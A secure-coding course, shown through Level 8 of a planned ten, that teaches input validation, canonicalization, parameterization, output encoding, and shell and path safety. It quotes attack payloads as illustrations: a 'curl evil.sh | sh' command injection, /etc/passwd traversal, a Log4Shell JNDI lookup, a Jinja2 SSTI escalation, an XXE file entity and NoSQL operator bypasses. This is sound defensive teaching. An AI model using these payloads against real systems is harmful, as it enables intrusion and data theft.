# Input Validation & Output Encoding — The Complete Ladder

Every application is a machine that takes strings from people it doesn't fully trust and hands those strings to interpreters that will happily execute them as instructions if you let them. That's the entire subject of this course: a single string, submitted once, that fans out to many destinations — a database, a web page, a shell, a filesystem, a template, a log — each with its own grammar for what counts as "just data" versus "code to run." This course teaches you to see that fan-out clearly, close each destination's gap with the right structural technique, layer real defense in depth around the structural core, prove the boundary holds instead of trusting it by inspection, and finally make the safe path the only path an entire engineering org actually walks.

By the end of Level 10 you'll be able to: map every source and sink a piece of user data touches in a real feature; design allowlist validators instead of leaky blocklists; canonicalize input so a validator can't be tricked by a different representation of the same attack; parameterize every interpreter you meet, not just SQL; pick the correct output encoder for HTML body/attribute/JS/CSS/URL contexts; eliminate command injection and path traversal structurally; recognize injection in template engines, NoSQL/LDAP/XML, and log formatters; tell a structural control from a compensating one and call out security theater; prove your defenses hold with fuzzing and exploit-then-fix tests; and design an org-wide platform standard that makes the safe way the easy way for everyone, not just you.

## How to use this lesson

Read it top to bottom once — each level assumes the vocabulary and habits of the ones before it. Then use it as a reference: when you're staring at a real feature, jump to the level whose "Prove it" artifact matches what you're trying to build (a boundary map, an allowlist spec, an encoder matrix, a hardened wrapper, an audit, a fuzz harness, a platform standard). Ask me to quiz you, walk through a real code snippet from your own work, or go deeper on any one concept — there's room in this conversation for all of that.

## The 10-Level Map

| Level | Tier | Capability |
|---|---|---|
| 1 | Novice → Developing | Map one value's every source and every sink it reaches in a real feature; separate the validation job from the encoding job |
| 2 | Developing | Design a complete allowlist (type, length, range, format) instead of a leaky blocklist, with explicit fail-closed rejection |
| 3 | Developing → Proficient | Canonicalize (decode, normalize, resolve) fully before validating or comparing, closing double-encoding and homoglyph bypasses |
| 4 | Proficient | Apply data/code channel separation (parameterization) to every interpreter — SQL, NoSQL, LDAP, GraphQL — not just SQL |
| 5 | Proficient | Build a correct encoder-context matrix for HTML body/attribute/JS/CSS/URL and audit a codebase's escape hatches |
| 6 | Proficient → Expert | Eliminate command injection via argv-array execution and path traversal via canonical-path containment checks |
| 7 | Expert | Extend the same discipline to templates (SSTI), structured-query operators, XML (XXE), and log formatters |
| 8 | Expert | Distinguish structural from compensating controls, diagram the layers around a real feature, and name residual risk honestly |
| 9 | Expert | Prove a validation/encoding boundary holds via fuzzing, property-based testing, and exploit-then-fix regression tests |
| 10 | Expert → Master | Design and roll out a secure-by-default platform standard — sanctioned libraries, CI gates, legacy migration — across an org |

---

## Level 1 — One String, Many Destinations

**Capability:** produce a complete source-to-sink map for a real feature, covering SQL, HTML, shell, filesystem, template, and log sinks.

**Concepts in this level's cluster:** the input/output pipeline (sources and sinks); validation vs. encoding as two separate jobs.

### Teaching

Picture one string — a support-ticket subject line, submitted once — getting loaded onto six trucks bound for six different countries. Customs at each border confiscates something different: the SQL border confiscates unescaped quotes, the HTML border confiscates unescaped angle brackets, the shell border confiscates semicolons and backticks, the filesystem border confiscates `../`. Clearing customs at the first border proves nothing about the other five, and critically, the freight itself never changes — only what "safe" means at each destination changes. `Robert'); DROP TABLE tickets;--` is a perfectly ordinary, printable string. It's dangerous only in relation to a specific sink that will parse the quote and semicolon as syntax. "Is this input dangerous?" is unanswerable; "is this safe for the SQL sink? the shell sink? the HTML-attribute sink?" gives you six separate, answerable questions.

A **source** is any point where a value crosses from a less-controlled context into yours: request bodies and query strings (the obvious ones), but also headers you read for logic (`User-Agent`, `X-Forwarded-For`), cookies, uploaded file *names* (not just contents), webhook payloads, responses from other internal services ("internal" doesn't mean "already validated for your purposes"), and — the one people forget — **data read back out of your own database**. If a value was validated when a user submitted it at time T1, it is untrusted again at time T2 when a different code path reads it and hands it to a new sink the original validation never anticipated. This is second-order (stored) injection, and "it's already in our database" is not a security argument.

A **sink** is any interpreter that parses part of a string as *syntax* rather than inert data: SQL engines, HTML/DOM renderers, JS engines, shells, filesystem resolvers, template engines, XML/LDAP/NoSQL parsers, and log formatters (which downstream SIEMs or log viewers may render as HTML). The defining property is that some substring of your "harmless" data — a quote, an angle bracket, a `../` — has a second meaning to that interpreter.

Draw the pipeline as a fan-out, not a line: source → validate → canonical storage → [SQL sink, HTML body sink, HTML attribute sink, shell sink, filesystem sink, template sink, log sink], each needing its own treatment. The critical detail: storage sits between validation and encoding, and storage should hold the **raw canonical value**, never a pre-encoded one. If you HTML-encode a value before storing it, you've encoded for the wrong destination the moment it needs a SQL query or a shell argument later, and you've corrupted the data itself. Encoding is a property of the *value-sink pair*, not the value — it has to happen right before each sink, every time, independently.

**Validation and encoding are not the same dial turned to different strengths.** Validation asks "is this well-formed and permitted?" — it runs once, near the source, and it accepts-or-rejects the whole value based on the business rule (length, type, enum). Encoding asks "how do I write this so THIS interpreter can't parse it as syntax?" — it runs every time, at every sink, and it transforms rather than rejects, based on the destination's grammar. `Robert'); DROP TABLE tickets;--` passes validation cleanly (it's a normal-length printable string) — validation has no opinion on quotes, that's encoding's (or better, parameterization's) job at the SQL sink. Conversely, a 50,000-character subject line or a `priority` of `"super-urgent"` sails through every encoder untouched — that's a validation failure. You need both, running at different points, and you need to know which one is missing at each sink.

The workflow: pick one value, name its source (and whether it's re-read from storage — a second source at a second boundary), trace every sink by grepping the database column name (not just the request key, since that catches second-order reads), classify each sink's destination language, ask the two questions independently per sink (validated at source? correctly encoded at this sink?), and fix nearest-the-sink first, because that's what actually closes the vulnerability regardless of what slipped past validation.

**Prove it:** Build a boundary map for one real feature — a table of Sink | Where in code | Destination syntax | Validation present? | Encoding present? | Missing job | Fix. Six to ten rows is normal for one text field with real fan-out (a support ticket subject reaching a SQL insert, a dashboard render, an admin tooltip, a thumbnail-gen shell call, a PDF export filename, a confirmation email template, and an audit log — each needing a different treatment).

---

## Level 2 — Designing Allowlists

**Capability:** write a complete allowlist spec (type, length, range, format) with explicit fail-closed rejection behavior.

**Concepts in this level's cluster:** allowlist (positive) validation design.

### Teaching

Two bouncers. The first has a list of known troublemakers and waves through anyone not on it — new disguises, new techniques, a shaved beard, and the list is always one incident behind. The second has a guest list; if you're not on it, you don't get in, full stop, no matter how convincing you are. Denylists are the first bouncer, allowlists the second. A denylist tries to enumerate an infinite, adversarial, ever-growing space of "bad." An allowlist only has to describe a small, boring, closed space of "good" — everything else, known or not yet invented, is rejected by default.

The same handful of bypass techniques defeats denylists repeatedly because they all exploit the same gap — the denylist enumerated *strings*, but the interpreter operates on *meaning*, and there's always more than one string carrying the same meaning: case variation (`<ScRiPt>` bypasses a check for `<script>`), encoding variation (`%2e%2e%2f` bypasses a check for `../`), whitespace/null insertion, double/nested encoding, Unicode homoglyph or normalization mismatch (`аdmin` with Cyrillic а bypasses a check for `admin`), and synonym/equivalent constructs.

Every rigorous allowlist spec is built from four dimensions, and skipping any one leaves a gap: **type** (what kind of value, structurally — an integer that arrives as form data should be parsed as one, not regex-matched as string-that-looks-numeric), **length** (min *and* max, measured in the unit that matters — bytes, not characters, if it hits a fixed-width column), **range/set** (explicit permitted values or numeric bounds, compared exactly, no "starts with" leniency), and **format** (usually a regex, anchored at both ends, every quantifier bounded by the length constraint). A value passing three of four dimensions but failing the fourth is still rejected — that's what "fail closed" means: rejected is the default state, and the validator's job is to earn a pass.

Allowlist validation is not the same job as output encoding — a perfectly validated username still needs HTML-entity encoding before an HTML sink and a parameterized slot before a SQL sink. Validation narrows what can exist; encoding neutralizes what's about to be interpreted.

The workflow: name the field and enumerate every sink it reaches; pick the narrowest structural type; set length bounds on both ends; define the range/permitted set; write the anchored, bounded format regex; **decide reject vs. sanitize-and-continue, and default to reject** — sanitizing (stripping, truncating) means the checked value and the stored value diverge, which is where collision bugs live (two people registering `admin` and `adm in`, which a "friendly" strip-spaces sanitizer collapses into the same stored value, silently overwriting one); specify the exact rejection behavior (status code, generic error, what gets logged — never the raw payload into a log an attacker could poison); and test against a bypass corpus, not just valid examples.

A worked `username` spec: type = string (reject non-UTF-8 before this check runs); length = 3–30 chars after Unicode normalization; range/set = ASCII lowercase, digits, underscore only; format = `^[a-z][a-z0-9_]{2,29}$`; reserved set = a small curated denylist of `admin`/`root`/etc. checked *after* the format regex — a bounded, curated denylist layered on top of allowlist structural rejection is fine; a denylist *as* the perimeter is not. Rejection contract: HTTP 422, fixed machine-readable body, never a 200 with a silently corrected value.

**Prove it:** For one real field, produce the four-dimension table (type/length/range/format), the rejection contract, and a bypass corpus test suite — empty string, boundary-length-plus-one, uppercase, Cyrillic homoglyph, trailing whitespace, `<script>`-embedded, and at least one accept case, so the corpus proves "correctly strict" rather than "rejects everything."

---

## Level 3 — Canonicalize Before You Validate

**Capability:** canonicalize fully — decode every layer, normalize Unicode, resolve paths — before every validation or comparison.

**Concepts in this level's cluster:** canonicalization and normalization.

### Teaching

Airport security checking passports against a no-fly list: if ten people can present a passport for "John Smith" — one in Cyrillic look-alikes, one URL-encoded, one with a Unicode ligature — and the guard compares raw bytes against the list's one spelling, every one of them sails through. The guard needed to convert every passport to one standard representation *before* comparing. That's canonicalization: a validator inspects a string and makes a promise about it, but if a downstream component decodes, normalizes, or resolves that string differently than the validator did, you validated a string that never actually existed at the sink.

This is subtly different from Level 2's allowlist design: Level 2 is *what shape* of value you'll accept; Level 3 is making sure the value you're checking the shape of is the *actual* value the sink will consume, not a stand-in for it.

Four distinct ways a string has more than one representation:

**Layered decoding (double-encoding).** A validator that runs after *k* decode operations only sees the string with *k* layers removed; any encoding an attacker applies beyond *k* layers is invisible to the validator but very visible to the sink if the sink decodes further. `%2e%2e%2f` slips past a regex checking for literal `../`, then the framework URL-decodes it once downstream, revealing the traversal. Double-encode again (`%252e%252e%252f`) to slip past a filter doing exactly one decode-and-check pass if there's a second decode further downstream.

**Unicode normalization and confusables.** The same visual character can have different code point sequences — precomposed é (NFC) vs. e + combining accent (NFD) — so `===` returns false for visually identical strings, silently breaking equality checks and allowlist filters written against one form. Separately, **homoglyphs** are different characters that render identically: Cyrillic а (U+0430) looks exactly like Latin a. `аdmin` can be registered right next to `admin` for impersonation, or `аpple.com` typed with Cyrillic slips past a naive domain check — this is IDN homograph phishing. A third trick: case-folding and width-folding edge cases (fullwidth `Ａ` vs `A`, Turkish İ/i).

**Parser differentials.** Two components parse the "same" string differently — a load balancer's URL parser and your app's disagree about a semicolon or malformed percent-encoding. `isSafeUrl('http://2130706433/')` (decimal form of 127.0.0.1) passes a hostname check written for dotted-quad patterns because `parsed.hostname` returns the literal string `"2130706433"`, but the OS resolver still connects to `127.0.0.1` — this is the classic SSRF-filter bypass shape. The fix: resolve to the canonical IP using the exact resolution path the fetch call will use, before checking it.

**Path and structural resolution.** `.` and `..` segments, symlinks, and mixed separators mean a path string doesn't tell you what file it resolves to until something walks it. `/var/uploads/../../etc/passwd` contains `uploads`, so a naive substring allowlist check passes it — but it resolves nowhere under `/var/uploads`.

The common thread: **the validator and the sink must agree on what the string means, not just what bytes it contains.** Named real-world instances worth recognizing: IIS's Unicode/double-decode traversal (2000), PHP's null-byte injection (pre-5.3.4), punycode/IDN homograph phishing, and HTTP request smuggling (a parser differential at the protocol-framing level).

The fix, always the same shape: (1) identify every decode/parse step between input and sink by reading the actual framework source, not guessing; (2) collapse decoding to the fewest stages, in one place, before validation; (3) normalize Unicode to a fixed form (usually NFC) before any comparison or storage; (4) resolve paths to canonical absolute form (`realpath`, not just dot-segment collapsing — symlinks are a second layer of indirection that only a `realpath`-style call actually walks) before checking containment; (5) validate the canonical form, and only the canonical form; (6) make re-decoding impossible downstream — the sink should receive the already-canonical value.

**Prove it:** Pick one validator and build a bypass catalog — five payloads that currently slip past it, plus the canonicalize-then-validate fix for each, locked in as a permanent regression test (this is the seed of Level 9's exploit-then-fix suite).

---

## Level 4 — Parameterization Beyond SQL

**Capability:** apply data/code channel separation consistently across SQL, shell, NoSQL, and template interpreters.

**Concepts in this level's cluster:** parameterization as structural data/code separation.

### Teaching

Everyone knows "use prepared statements to stop SQL injection," but fewer can say *why it works* in a way that transfers to the next interpreter. Picture a customs shipping manifest — a preprinted form with fixed fields and blank lines. Whatever you write in a blank, even `Destination: Antarctica` in block letters, never becomes a new field, because the form's structure was fixed and printed before you picked up a pen. That's a prepared statement: the database parses the query's structure (`SELECT * FROM users WHERE email = $1`) *before* it ever sees your value; the value arrives on a separate channel and fills exactly one blank, never re-parsed as syntax.

**Every interpreter that turns a string into instructions has a structure channel and a data channel**, whether or not its client library calls it a prepared statement. There are exactly two ways to make the "structure or data?" question safe: the **structural fix** (parameterization) — structure and data travel on separate channels, so untrusted bytes are never eligible to be parsed as syntax, eliminating the vulnerability class by construction; and the **compensating fix** (escaping) — they still share one channel, but every special character gets neutralized, which works only if the escaping function is exactly correct for that grammar, at every call site, forever, including edge cases (charset mismatches, dialect quirks) nobody thought of.

The generalization table: SQL has prepared statements/bind parameters as its structure/data split. MongoDB's structure channel is the filter *object shape* your code writes; the data channel is primitive leaf values — but an untyped object spread directly into a query lets an attacker supply operators (`$gt`, `$ne`, `$where`) instead of values, which is operator injection, not string injection. LDAP has no standard bind-parameter API — the structural substitute is a filter-builder AST that escapes leaf values at serialization time. GraphQL ships a native mechanism, **variables**, that's underused — building a query document by string-interpolating values reintroduces exactly the SQL-shaped risk into a system that already has the fix built in. Redis and the shell (covered fully in Level 6) use argv-style separation.

One boundary case: placeholders only work for *value* positions — they can't stand in for identifiers (table/column names) or keywords (`ASC`/`DESC`). `ORDER BY $1` isn't valid parameterized SQL because the database needs the column name at parse time. The fix for identifier/keyword positions is an allowlist mapping the user's choice to a fixed, code-owned identifier (Level 2's discipline) — not harder escaping.

Worked MongoDB fix: instead of `db.collection('users').findOne(req.body)` (which lets `password: {"$gt": ""}` bypass auth) or `$where: \`this.username == '${input}'\`` (a scripting sink — `$where` executes arbitrary JS server-side and its structural fix is deletion, not encoding), validate with a schema first (`const {username, password} = loginSchema.parse(req.body)`) so the leaf can never itself be an operator object.

The workflow: enumerate the interpreters actually present via the real dependency list; grep every call site per interpreter type; classify each into (a) already parameterized — verify, don't trust the library name, (b) escaping-only — audit for correctness, (c) raw concatenation — rewrite now, (d) no parameterized API exists — needs a documented structural substitute; rewrite (b)/(c); for true (d) cases centralize escaping into one tested, security-critical function.

Pitfalls worth internalizing: ORMs that parameterize by default still ship an escape hatch (`sequelize.literal()`, `knex.raw()`) that reintroduces the exact vulnerability under deadline pressure — grep for these first; second-order injection (a value stored safely via parameterized INSERT can still be concatenated unsafely into a *different* query later); "we escape all the quotes" is not the same guarantee as bind parameters (MySQL clients escaping with the wrong connection charset let attackers smuggle an unescaped quote through via multi-byte sequences); fixing the GraphQL document layer does nothing for what the resolver does with the variable once it has it — parameterization at one hop doesn't propagate to the next interpreter the value reaches.

**Prove it:** Inventory every interpreter call site in one real service — file:line, interpreter, call, before, fix, test added — plus a written note on which interpreters have no native parameterized API and what structural substitute was adopted.

---

## Level 5 — Building a Context-Aware Encoder

**Capability:** build a correct encoder-context matrix for a page/component and know the framework's auto-escaping defaults; audit every escape-hatch API.

**Concepts in this level's cluster:** context-aware output encoding.

### Teaching

A single display name — `O'Brien <3 & Co.` — headed to five destinations: an `<h1>`, a tooltip attribute, a `<script>` block seeding a JS variable, a link's `href`, and a CSS custom property. **There is no single "safe" version of this string.** HTML-escaping it satisfies the `<h1>` and the attribute, but the JS-string context wants backslash escapes, not `&amp;`; the URL context wants percent-encoding; CSS wants yet another scheme. Encoding is not a valve turned once upstream — it's a function of where the value is about to be interpreted, applied immediately before it lands there.

Think of every render call as a tiny compiler: the template is source, the sink is the target language, and each of HTML body / HTML attribute / JS string / URL / CSS is a genuinely different target language. When a framework says "auto-escaping is on," it almost always means one context — HTML body — and that single default lulls people into thinking one function covers everything.

The five contexts and their dangerous characters: **HTML body** (`< > &`, HTML entity encode); **HTML attribute** (`" ' & < >`, and always quote the attribute — never leave one unquoted, since whitespace inside an unquoted attribute ends it and starts a new one, the classic `x onmouseover=alert(1) y` bypass); **URL component** (`& = ? # / %`, `encodeURIComponent` per component, never the whole URL at once — encoding a full URL breaks its own structural `://` and `?`); **JS string** (`" ' \` plus `</script` sequence — HTML entities like `&quot;` are inert inside a JS string literal because the JS parser never decodes them, so a raw `"` still breaks out); **CSS value** (`" ' \ ( )`, prefer a strict allowlist like hex-color over trying to encode, since CSS can exfiltrate data via `url()`).

Nested contexts are the worst case: `<a href="javascript:doStuff('{{value}}')">` is HTML attribute, then URL scheme, then JS string — each layer needs its own encoding applied inside-out, and getting the order wrong can create a hole neither individual step would. The right response to a nested sink is usually to redesign it (a real `addEventListener`, data passed via `dataset`) rather than stack three encoders. Another nested trap: `JSON.stringify()` handles the JSON layer but does not neutralize a literal `</script>` substring inside a JSON string value — the HTML tokenizer scans for `</script` before the JS parser ever runs.

Auto-escaping defaults and their escape hatches, by framework: React/JSX auto-escapes, hatch is `dangerouslySetInnerHTML`; Vue auto-escapes, hatch is `v-html`; Angular, hatch is `bypassSecurityTrustHtml()`; Django/Jinja2, hatch is `|safe`/`mark_safe()`; Handlebars auto-escapes body (and happens to cover attributes too, but that's a property of *this* engine's entity set, not a portable assumption), hatch is triple-stache `{{{ }}}`; Go's `html/template` is the standout — it parses the template itself and picks HTML/attr/JS/URL/CSS encoding automatically per slot, including nested cases, because it understands HTML grammar rather than seeing a syntax-blind text stream. Nearly every real-world templating XSS today lives in an escape hatch: it's a two-character difference from the safe form, it reads as "I know what I'm doing," and it never gets revisited. The single most common real pattern: a hatch opened for a trusted source (admin-authored, sanitized release notes) gets reused eighteen months later for a different, untrusted caller (`<ReleaseNotes html={user.bio} />`) — the hatch is still open, the trust assumption that justified it is gone, and it's invisible from the component's own code.

The workflow: pick a page/component with real user-influenced output that has more than one sink for the same value (mismatches hide there); list every sink the value reaches, following it through includes and partials; classify each sink's context; name the correct encoder by function name, not vibes ("JSX text-child auto-escape, which HTML-entity-encodes `< > &`" — if you can't say that, you haven't verified it); grep the codebase for every escape hatch and trace each backward to its input source; flag mismatches (body-encoding used in a JS-string context, no encoding in a URL component); check for double-encoding too (a value HTML-escaped by both the ORM and the template engine produces literal `&amp;amp;` — a correctness bug that signals nobody owns encoding for that field).

**Prove it:** Build a two-part encoder-context matrix for one real page — Part 1, a sink inventory table (Value | Sink | Context | Encoder used today | Correct encoder | Status); Part 2, an escape-hatch audit (Escape hatch | File:line | What flows in | Trusted source? | Verdict: OK/VULNERABLE/FRAGILE/NEEDS VERIFICATION), with reasoning written out for every OK so it survives the next refactor.

---

## Level 6 — The Shell and the Filesystem: Argv Arrays and Path Containment

**Capability:** consistently use argv-array execution and canonical-path containment checks, with tests proving traversal and metacharacter payloads are neutralized.

**Concepts in this level's cluster:** shell and filesystem interpreter boundaries.

### Teaching

A shell is a tiny programming language that reads a string as source code; a filesystem is a tree that reads a string as a route through it. Both parse a value you hand them. `exec('libreoffice --convert-to pdf ' + filename)` hands a string to `/bin/sh`, which happily treats `; curl evil.sh | sh` appended to a filename as a second command. `fs.readFile(path.join(reportsDir, req.query.name))` hands a string to the filesystem's path resolver, which happily treats `../../../../etc/passwd` as a perfectly legal route that has nothing to do with `reportsDir`. Neither fix is "add validation" — the fix is the same structural move as Level 4: stop asking the interpreter to parse a mixed string of structure and data.

**Command injection.** `child_process.exec()`, `os.system()`, `subprocess.run(cmd, shell=True)`, and backticks all spawn `/bin/sh -c "<string>"` and let that shell tokenize it. A shell is a rich grammar: `;` ends and starts commands, `&&`/`||` chain conditionally, `|` pipes, `` ` ``/`$()` run and splice command substitution, `>`/`>>`/`<` redirect, `*`/`?` glob, `${IFS}` expands as a field separator (a classic bypass for "no spaces allowed" filters). Blocklisting metacharacters is the same losing game as blocklist validation anywhere — shells disagree with each other on the set, and there's always one more encoding.

**The fix: argv-array execution.** The actual OS primitive is `execve(path, argv[], envp[])` — a syscall taking a program path and an *already-split* array. No shell is invoked, no string is tokenized. `execFile()`/`spawn()` with `shell: false`, Python's `subprocess.run([...])` with `shell=False` (the default), Go's `exec.Command(name, args...)`, Java's `ProcessBuilder(List<String>)` all call this primitive directly — a value passed as an array element arrives at the target program as one literal argument, semicolon and all, because there's no shell left to notice the semicolon means anything. This is L04's parameterization move generalized: argv is the process-execution analog of a SQL bind parameter. One adjacent trap that survives the fix: **argument injection** — if user input becomes a whole argument starting with `-`, the *target program's own argument parser* (a separate interpreter) may treat it as a flag rather than data; the `--` positional-args separator (`git log -- "$userInput"`) tells well-behaved CLI parsers "everything after this is data."

**Path traversal.** `path.join(uploadsRoot, userInput)` is pure string concatenation — it doesn't enforce a boundary, and `userInput = "../../../../etc/passwd"` produces a syntactically valid escape. Sharper trap: `path.resolve(root, userInput)` treats a leading-absolute `userInput` as *replacing* root entirely — `path.resolve('/var/app/uploads', '/etc/passwd')` evaluates to `/etc/passwd`, not an error. Even resolving dot-segments doesn't reach the true target: **symlinks** are a second layer the filesystem silently follows, and a file inside an allowed directory can be a symlink to `/etc/shadow`. Only a `realpath`-style call (`fs.realpathSync`, `os.path.realpath`, `filepath.EvalSymlinks`) actually asks the OS to walk the chain — this is Level 3's canonicalize-before-validate applied specifically to the filesystem: resolve dot-segments *and* symlinks *and* separator normalization before checking containment.

The workflow, shell side: grep for every shell-out (`exec(`, `shell=True`, backticks); ask whether you actually need shell features (pipes, globbing) or just one program with fixed arguments — usually the latter; replace with argv-array calls where the *program name* comes from a fixed allowlist, never from user input; prefer an absolute known path to the executable over `PATH` lookup, so nothing writable earlier in `PATH` can substitute a different binary.

The workflow, filesystem side: define one `ALLOWED_ROOT` constant per feature (never treat "the filesystem" as one undifferentiated root); reject structurally impossible input immediately (null bytes, non-strings); resolve against the root; canonicalize with `realpath` (if the target doesn't exist yet — you're creating it — canonicalize the parent and re-attach the leaf); check containment on the *canonical* result with `resolved === canonicalRoot || resolved.startsWith(canonicalRoot + pathSeparator)` — the trailing-separator half is not optional, because `startsWith(canonicalRoot)` alone lets `/var/app/data-secret/x` pass a check meant for `/var/app/data`; on failure, reject generically without echoing the resolved path back (an information-disclosure leak).

Pitfalls: "just this once" shell-outs are almost never the security-critical path, they're the convenience feature added later (a debug ping tool, a thumbnail generator) — grep as a standing CI check, not a one-time audit; **zip-slip** is this exact vulnerability wearing a costume — archive entry names can contain `../`, so extraction needs the same resolve-then-contain function as any other user path; trusting `PATH` lookup for the executable name even with a perfect argv array; the check-then-open race (TOCTOU) between containment check and actual file open.

**Prove it:** Ship a small hardened wrapper pair (`safe-exec.js` with an executable allowlist and argv-only execution, `safe-file.js` with realpath-then-contain) plus a test file proving a shell-metacharacter payload arrives as one inert argv element and every traversal variant (dot-dot, absolute override, prefix-collision, symlink) is rejected.

---

## Level 7 — The Long Tail of Interpreters: Templates, Logs, and Structured Queries

**Capability:** produce a stack-wide interpreter audit covering template engines, NoSQL/LDAP/XML operators, and log formatters, with a named fix for each.

**Concepts in this level's cluster:** the long tail of interpreters.

### Teaching

Every team learns to fear SQL and the shell, parameterizes queries, stops shelling out, and calls injection solved. It isn't. Most non-trivial stacks have five or six more interpreters hiding in plain sight, none of which look like "a database" or "a shell command." A template engine is an interpreter: `{{ user_input }}` is data, but `render(user_input)` — where user input *becomes the template itself* — is a program you just let a stranger write. A log line is an interpreter's input twice over, and Log4Shell (CVE-2021-44228) is the canonical proof: the logger's own message-lookup syntax (`${jndi:ldap://attacker/x}`) was expanded even inside attacker-controlled *content*, with no access to application code required — the mere act of logging a string triggered RCE.

**SSTI (server-side template injection)** happens specifically when user input *becomes the template source*, not when it's passed as a variable into a fixed template. `render_template("welcome.html", name=user_supplied_name)` is safe — output-encoding territory (Level 5). `render_template_string(f"Welcome, {user_supplied_name}!")` is SSTI — if the name is `{{7*7}}`, it prints `49`, and Jinja2's well-known escalation (`{{ ''.__class__.__mro__[1].__subclasses__() }}`) walks the object graph to reach `os.system`. Freemarker, Velocity, Twig, and ERB all have documented RCE-via-SSTI chains. The fix isn't "sandbox it harder" (sandbox escapes are a recurring CVE category — a compensating control, per Level 8, not a structural one) — it's removing the code path where user input ever reaches a template-*compile* call. Related variants: expression-language injection (Struts2's OGNL — CVE-2017-5638, the Equifax breach; Spring's SpEL) evaluates attacker-influenced expressions the same way outside a traditional templating context; client-side template injection (CSTI) is the browser-side analog in Angular/Vue.

**NoSQL/structured-query operator injection.** Teams assume "we use Mongo, we're not vulnerable to injection" because queries are objects, not strings — but a JSON body deserialized straight into a filter lets an attacker supply *operators*: `{"username": "admin", "password": {"$ne": null}}` matches any non-null password, an auth bypass. `$where` is worse — raw JavaScript evaluated server-side. The same shape recurs in LDAP filters built by concatenation (`*)(uid=*))(|(uid=*` rewrites the filter's boolean logic) and Elasticsearch's `query_string`/`script` fields. The generalizing lesson: a query interface being "structured" doesn't make it safe — it only changes what the attacker has to control (keys/operators instead of string fragments). The fix: allowlist the field names and value types the caller may supply, reject anything else outright, never blocklist dangerous operator names (new ones get added to databases over time).

**Log injection/forging.** A value like `admin\n2024-01-01T00:00:00Z INFO User admin authenticated successfully` written unescaped into a login-failure log fabricates a success line an incident responder may take at face value — CRLF injection applied to the logging sink. JSON-structured logging reduces but doesn't eliminate the risk: a log *viewer* rendering a field as HTML is a stored-XSS sink regardless. The fix: strip/escape control characters before the value reaches the logger, and disable the logging library's own interpolation/lookup feature at the config level regardless of whether you think you're using it.

**XXE (XML external entity injection).** Many XML parsers resolve `<!DOCTYPE>` declarations and external entities by default — `<!ENTITY xxe SYSTEM "file:///etc/passwd">` substitutes the file's contents into `&xxe;` before your code ever sees "data." `SYSTEM "http://169.254.169.254/..."` turns the same primitive into SSRF against cloud metadata; a self-referential entity is a "billion laughs" DoS. The trap: XML shows up unlabeled — SOAP, RSS, SVG uploads (SVG is XML), SAML assertions, and `.docx`/`.xlsx`/`.pptx` (all ZIP archives full of XML). The fix is a parser-configuration change (disable DTD processing and external entity resolution) applied at every construction site, ideally behind one shared helper — not a content sanitizer, and *not* "we validated against an XSD," since schema validation happens after the parser has already resolved entities during parsing.

The workflow: enumerate every interpreter per ecosystem via grep (template calls, `.find(req.body`, `$where`, XML parser constructors, the logging config); classify each hit as user input becoming *structure* (this lesson's class) versus a leaf *value* (Level 5's class); check the engine's mode (logic-full vs. sandboxed template, DTD-processing default, logger lookup expansion); apply the matching structural control, preferring "impossible by construction" over "we sanitize it"; verify with a real probe per type (submit `{{7*7}}`, submit `{"$ne": null}`, feed a `SYSTEM` file entity, log a literal newline) — not just a code read.

**Prove it:** Produce a stack-wide interpreter audit — one row per interpreter *instance* (not type; three XML-parser construction sites need three rows) — with columns Interpreter | Where used | Input source | Current posture (SAFE/VULNERABLE/NEEDS REVIEW) | Required fix | Verification probe | Owner. Triage by reachability and blast radius: unauthenticated + RCE-class first.

---

## Level 8 — Layering Compensating Controls Without Theater

**Capability:** diagram the structural core and every compensating layer around a real feature, with residual risk stated honestly for each.

**Concepts in this level's cluster:** defense in depth.

### Teaching

A bank vault door is the structural control — engineered so the door does not open without the combination, full stop. The guard, cameras, silent alarm, and dye packs are compensating controls: they don't stop the vault from being empty of protection, they reduce damage *if* something upstream fails and buy time to respond. A bank that skips the vault door and hires three guards instead has a lot of security spend and no vault door — the first person with a crowbar who knows the guard rotation walks out with the cash. That's security theater: controls that create the appearance of protection without meaningfully reducing what an attacker can accomplish, usually because they're substituting for a structural fix a team is avoiding.

Every earlier level in this course has been about structural controls — changes to how code is built so an entire vulnerability class becomes a category error, not just improbable. **Compensating controls sit outside the code path**, observing traffic, headers, or process behavior, intervening on pattern-matching or policy rather than understanding your actual data flow. Structural controls live inside the code path, know the value's real type/source/destination, and fail (if at all) not at all — by design. Compensating controls live outside, know only patterns or coarse policy, and their failure mode is bypass: a novel payload, an encoding trick, an allowed-but-abused channel. Structural controls cost more to add (often a refactor) but are prohibitively expensive to bypass; compensating controls are cheap to add (a header, a rule) and variably cheap to bypass.

Three compensating controls worth naming individually. **CSP (Content-Security-Policy)** is a browser-enforced allowlist for what a page may load/execute — a second line of defense if your Level 5 encoding has a gap and a `<script>` tag lands on the page anyway. But CSP with `unsafe-inline` in `script-src` provides approximately zero protection against reflected XSS, because `unsafe-inline` permits exactly the thing CSP exists to block — a shockingly common misconfiguration, usually added to unblock a vendor's analytics snippet. **WAF rules** pattern-match request bodies against known-bad signatures; they catch the lazy, the automated, and unmodified public exploits, but not a payload the vendor's signature set hasn't seen, one split across parameters, or one that's semantically malicious but syntactically clean. A WAF is a rate-limiter on unsophisticated attacks, not a validator — it doesn't know your `age` field should be an integer 0–150. **Egress filtering** restricts what your servers can reach outbound; it's the standard compensating control for SSRF, stopping a tricked fetch from reaching an internal metadata endpoint even if input validation on the URL was weak — but it does nothing for anything still inside the allowed egress range.

The common thread: every compensating control reduces blast radius for a failure that already happened; none of them prevents the failure. That's legitimate defense-in-depth, as long as everyone agrees which layer is actually load-bearing. Theater starts when a compensating control gets described, in a design doc or review, as *the* fix, and the structural gap it's covering never gets a ticket.

The workflow: identify the structural core for a feature by naming the actual mechanism that makes the outcome impossible (not reduced — impossible); if you can't name one, that's the finding, write it down before adding any compensating layer; enumerate every compensating layer actually around that core (browser policy, network edge, egress, runtime sandboxing, monitoring) — not a generic checklist, only what actually applies; for each layer, state the specific bypass that defeats it ("CSP is on" is not a security property; "CSP is on with `script-src 'self'`, no `unsafe-inline`, bypassable only by an XSS in a same-origin script we control" is); state the residual risk cumulatively after each layer, as a chain, showing it never hits zero, just shrinks; flag any compensating control standing in for a missing structural fix as the finding to escalate, not paper over.

A worked example — a link-preview fetcher with an SSRF risk — layers monitoring (bypass: slow-and-low fetch rate under threshold) around egress filtering (bypass: DNS rebinding, where a URL resolves to a public IP at validation time and an internal IP at fetch time) around a structural URL-validation-plus-resolved-IP-recheck core (bypass: none known if resolve-then-check-then-fetch happens atomically). The cumulative residual-risk statement names exactly what's still true after all three layers and what ticket tracks closing the remaining TOCTOU gap.

